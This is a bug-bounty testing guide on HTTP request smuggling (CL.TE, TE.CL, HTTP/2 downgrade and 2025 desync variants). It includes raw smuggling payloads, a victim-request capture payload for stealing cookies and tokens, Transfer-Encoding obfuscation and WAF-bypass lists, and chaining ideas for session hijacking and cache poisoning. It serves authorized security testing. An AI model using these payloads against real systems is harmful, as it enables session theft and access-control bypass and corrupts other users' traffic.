# HTTP Request Smuggling

## Overview
Request smuggling exploits discrepancies between how a front-end proxy and back-end server parse HTTP request boundaries (Content-Length vs Transfer-Encoding), allowing an attacker to "smuggle" a hidden request that is prepended to another user's next request.

---

## Why It Happens
- Front-end (CDN/load balancer) and back-end disagree on which framing header takes priority
- Some servers ignore `Transfer-Encoding: chunked` when it's obfuscated
- HTTP/1.1 and HTTP/2 downgrade paths introduce parsing ambiguity
- Back-end servers may process a partial body as the start of the next request

---

## Testing Mindset
- This is a server infrastructure vulnerability, not an application code bug
- Best targets: apps behind Nginx/HAProxy/Akamai fronting Apache/IIS/Node backends
- H2.CL and H2.TE (HTTP/2 downgrade variants) are the most common modern form
- Impact ranges from cache poisoning to full request hijacking → ATO
- Testing must be done carefully — a smuggled request can corrupt legitimate user traffic

---

## Where To Test
- Any application behind a reverse proxy or CDN
- Applications with HTTP/2 front-end and HTTP/1.1 back-end
- Load-balanced applications (different backend instances interpret differently)

---

## Testing Methodology

### Step 1 — Detect HTTP/2 Support
```
Send HTTP/2 request to target
Check response headers for HTTP/2 indicators
Use Burp Suite with HTTP/2 enabled
```

### Step 2 — Test CL.TE (Content-Length takes priority on front-end, Transfer-Encoding on back-end)
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```
If the back-end processes `X` as the start of the next request → timing delay or error = CL.TE confirmed.

### Step 3 — Test TE.CL (Transfer-Encoding takes priority on front-end, Content-Length on back-end)
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

1
X
0


```
Timing delay or error on the back-end = TE.CL confirmed.

### Step 4 — Obfuscate Transfer-Encoding
Front-ends may ignore a malformed TE header while back-ends process it:
```
Transfer-Encoding: xchunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding:[tab]chunked
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding
 : chunked
```

### Step 5 — H2.CL / H2.TE (HTTP/2 Downgrade)
Send via HTTP/2 with a `Content-Length` header that doesn't match the actual body length:
```
:method POST
:path /
:authority target.com
content-type application/x-www-form-urlencoded
content-length 0

GET /admin HTTP/1.1
Host: target.com
```
If the front-end rewrites to HTTP/1.1 and the back-end uses the injected Content-Length → request splitting.

### Step 6 — Confirm via Differential Response
Use two techniques to avoid disrupting real users:

**Timing-based (safe):**
Send the smuggled body as a partial chunk. If response is delayed ~10 seconds, a body timeout occurred on the back-end = confirmed.

**Response-based (less safe in production):**
Smuggle a `GET /404notfound` → if the response to a normal subsequent request returns 404 or different content, the smuggled request affected it.

### Step 7 — Exploit: Capture Victim's Request
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 130
Transfer-Encoding: chunked

0

POST /capture HTTP/1.1
Host: target.com
Content-Length: 800

search=
```
The next victim's request is appended to `search=`, and if `/capture` stores and reflects the `search` parameter, the victim's cookies/tokens appear in it.

---

### Step 8 — 2025 Desync Techniques ("HTTP/1.1 Must Die")

James Kettle's 2025 research reframes desync as a fundamental HTTP/1.1 upstream flaw and adds new primitives. Test these on top of the classic CL.TE/TE.CL:

- **0.CL desync**: the front-end treats the request as having no body (length 0) while the back-end reads a `Content-Length` body — the inverse of CL.0. Pairs with endpoints that ignore the body.
- **CL.0 desync**: the back-end ignores `Content-Length` and treats the body as a new request — common on endpoints that don't read a body (static files, redirects, some error paths).
- **Expect-based desync**: an `Expect: 100-continue` header changes how one hop parses the body, producing a CL.0/0.CL split some servers miss (the "standard Expect header" variant).
- **Header-permutation discovery**: systematically permute parsing-relevant headers — `Content-Length`, `Host`, `Transfer-Encoding`, `Max-Forwards`, `Range`, `Expect` — and classify each response as *hidden / visible / ignored / blocked / discrepancy*. A discrepancy between two hops is the bug.
- **HTTP/2 downgrade reintroduction**: servers/CDNs that advertise HTTP/2 but downgrade to HTTP/1.1 upstream re-expose smuggling (H2.CL / H2.TE). Confirmed at CDN scale (Akamai, Cloudflare, Netlify) in the research.
- **Tooling**: HTTP Request Smuggler **v3.0** and the **HTTP Hacker** Burp extension automate detection of these; always confirm with a timing or captured-prefix differential, never a single odd response.

> Remediation per the research is upstream HTTP/2 (and phasing out HTTP/1.1 for internal hops), not per-implementation patching.

---

## Filter / WAF / Validation Bypass

Smuggling itself is a parser-evasion technique; these obfuscations get a `Transfer-Encoding`/`Content-Length` past front-end filters.

- **TE header obfuscation**: `Transfer-Encoding: chunked` variants — leading space (` chunked`), tab, `x-chunked`, `chunked\r\nTransfer-encoding: x`, double headers, `Transfer-Encoding:\tchunked`.
- **Line-ending tricks**: bare `\n` vs `\r\n`, `\r` only, so one proxy terminates a header the other keeps.
- **Header casing / whitespace**: `transfer-ENCODING`, trailing spaces after the value, folded headers.
- **HTTP/2 downgrade (H2.CL / H2.TE)**: inject CRLF in H2 pseudo-headers/values that the downgrade to H2.1 re-introduces.
- **CL.0 / client-side desync**: endpoints that ignore the body let you prepend a request to the next one on the same connection.
- **Differential confirmation**: always confirm with a timing or captured-prefix differential, not a single odd response (avoid false positives from retries).

---

## Practical Test Cases

- CL.TE: mismatched Content-Length and chunked body → timing?
- TE.CL: correct chunked body, wrong Content-Length → timing?
- Obfuscated TE header: `Transfer-Encoding: chunked` with whitespace → processed differently?
- H2.CL: HTTP/2 with injected Content-Length mismatch
- Smuggle `GET /admin` — does a subsequent normal request return admin content?
- Burp HTTP Request Smuggler extension → automated scanning

---

## Burp Suite Testing

- **HTTP Request Smuggler extension**: automated detection of CL.TE, TE.CL, H2.CL, H2.TE
- **Repeater**: enable HTTP/2, send manual smuggling probes; disable "Update Content-Length" for smuggling tests
- **Scanner**: detects basic smuggling variants
- Ensure Burp is configured to allow HTTP/2 in proxy settings

---

## Automation Ideas

- **HTTP Request Smuggler** (Burp extension) — primary tool; runs all variants automatically
- `smuggler.py` — standalone Python smuggling detector
  ```bash
  python3 smuggler.py -u https://target.com/
  ```

---

## Common Developer Mistakes

- Using CDN/proxy that prioritizes CL while back-end prioritizes TE (or vice versa)
- Not stripping or normalizing TE headers before forwarding to back-end
- Enabling HTTP/2 on the front-end without proper request translation validation
- Allowing `Transfer-Encoding` in HTTP/2 headers (forbidden by spec but sometimes processed)

---

## Real Bug Bounty Scenarios

- **ATO via request capture**: CL.TE confirmed on a major e-commerce platform; smuggled POST captures next victim's `Authorization` header containing session token
- **Admin access via path smuggling**: H2.CL allows smuggling `GET /admin/users` → subsequent requests from real users receive admin panel in response
- **Cache poisoning via smuggling**: smuggled request poisons the cache entry for the homepage → malicious response served to all visitors

---

## Chaining Opportunities

- **Smuggling + XSS**: poison cache with XSS via smuggled response
- **Smuggling → Session Hijacking**: capture victim's cookies in smuggled request body
- **Smuggling + BAC**: bypass front-end access controls to reach restricted back-end paths
- **Smuggling + SSRF**: route smuggled request to internal back-end services

---

## Reporting Notes

- **Impact**: session hijacking, cache poisoning, access control bypass — often critical
- **Evidence**: timing proof + differential response; for session capture, redact captured tokens
- **Safety note**: always mention in report that you tested carefully to avoid impacting real users
- **Severity**: P1 for confirmed session capture or admin bypass; P2 for confirmed smuggling without full exploit

---

## References

- [PortSwigger — HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)
- [HTTP/1.1 must die: the desync endgame (2025 research)](https://portswigger.net/research/http1-must-die)
- [Black Hat USA 2025 — HTTP/1.1 Must Die whitepaper (Kettle)](https://i.blackhat.com/BH-USA-25/Presentations/US-25-Kettle-HTTP1-Must-Die-The-Desync-Endgame-wp.pdf)
- [PayloadsAllTheThings — Request Smuggling](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Request%20Smuggling)
